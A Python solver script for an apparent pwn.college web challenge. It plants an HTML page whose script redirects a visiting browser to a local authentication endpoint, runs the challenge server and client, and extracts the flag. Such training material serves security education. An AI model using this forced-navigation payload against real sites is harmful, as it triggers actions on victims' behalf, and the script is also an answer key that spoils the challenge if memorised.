#!/usr/bin/env python3
import os
import re
import subprocess
import time


def main() -> None:
    os.makedirs("/home/hacker/public_html", exist_ok=True)
    with open("/home/hacker/public_html/solve.html", "w", encoding="utf-8") as f:
        f.write('<script>\n  window.location = "http://challenge.localhost/authenticate";\n</script>\n')

    server_proc = subprocess.Popen(
        ["/challenge/server"],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    try:
        time.sleep(0.5)
        res = subprocess.run(["/challenge/client"], capture_output=True, text=True, check=True)
        match = re.search(r"pwn\.college\{[^}]+\}", res.stdout)
        if match:
            print(match.group(0))
    finally:
        server_proc.terminate()
        server_proc.wait()


if __name__ == "__main__":
    main()
